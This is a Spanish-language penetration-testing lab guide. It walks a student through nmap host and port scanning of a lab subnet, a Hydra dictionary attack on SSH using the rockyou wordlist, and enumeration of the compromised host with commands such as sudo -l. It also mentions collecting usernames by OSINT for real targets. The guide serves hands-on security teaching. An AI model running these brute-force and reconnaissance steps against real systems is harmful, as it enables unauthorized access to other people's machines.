# Laboratorio: Ubuntu SSH Lab

## Objetivo
Comprometer una maquina dentro de la red del laboratorio.

## Tareas
1. Descubrir la maquina victima en la red.
2. Identificar servicios abiertos.
3. Obtener acceso al sistema.
4. Enumerar el sistema comprometido.

## Paso 1 - Descubrir hosts
Escanea la red del laboratorio:

- Red objetivo: `172.18.0.0/24`
- Herramienta sugerida: `nmap`

Comando sugerido:

```bash
nmap -sn 172.18.0.0/24
```

## Paso 2 - Escaneo de puertos
Encuentra servicios abiertos en la maquina victima.

Comandos sugeridos:

```bash
nmap -sV <IP_VICTIMA>
```

```bash
nmap -p- -sV <IP_VICTIMA>
```

Preguntas guia:

- Que puertos estan abiertos?
- Que servicio corre en ellos?

## Paso 3 - Acceso al sistema
Si encuentras un servicio de acceso remoto:

- Intenta conectarte.
- Prueba credenciales conocidas.

Si no conoces la contrasena, realiza un ataque de diccionario con Hydra (solo en este entorno de laboratorio).

Nota: en este laboratorio el usuario objetivo es `student` (definido en `victim/Dockerfile`).
En un escenario real, si no conoces el usuario, primero debes obtener candidatos (OSINT, nombres comunes, correos, etc.) y probarlos con una lista de usuarios.

Comando sugerido con usuario conocido (`student`):

```bash
hydra -l student -P /usr/share/wordlists/rockyou.txt ssh://<IP_VICTIMA>
```

Ejemplo cuando el usuario no es conocido:

```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://<IP_VICTIMA>
```

Cuando Hydra encuentre la clave, prueba el acceso SSH con la contrasena obtenida.

Comando sugerido para SSH:

```bash
ssh student@<IP_VICTIMA>
```

## Paso 4 - Enumeracion
Una vez dentro del sistema, investiga:

- Usuario actual.
- Version del sistema.
- Permisos sudo.
- Archivos importantes.

Comandos sugeridos:

```bash
whoami
id
uname -a
cat /etc/os-release
sudo -l
ls -la /home/student
```

## Preguntas del laboratorio
1. Cual es la IP de la maquina victima?
2. Que puerto esta abierto?
3. Que servicio corre en ese puerto?
4. Cual fue la contrasena encontrada con Hydra?
5. Que usuario obtuviste al conectarte?

## Objetivos de aprendizaje
- Descubrimiento de red.
- Escaneo de puertos.
- Enumeracion de servicios.
- Acceso SSH.
- Enumeracion Linux.

## Nota
Este laboratorio es para practica en entorno controlado y con fines educativos.
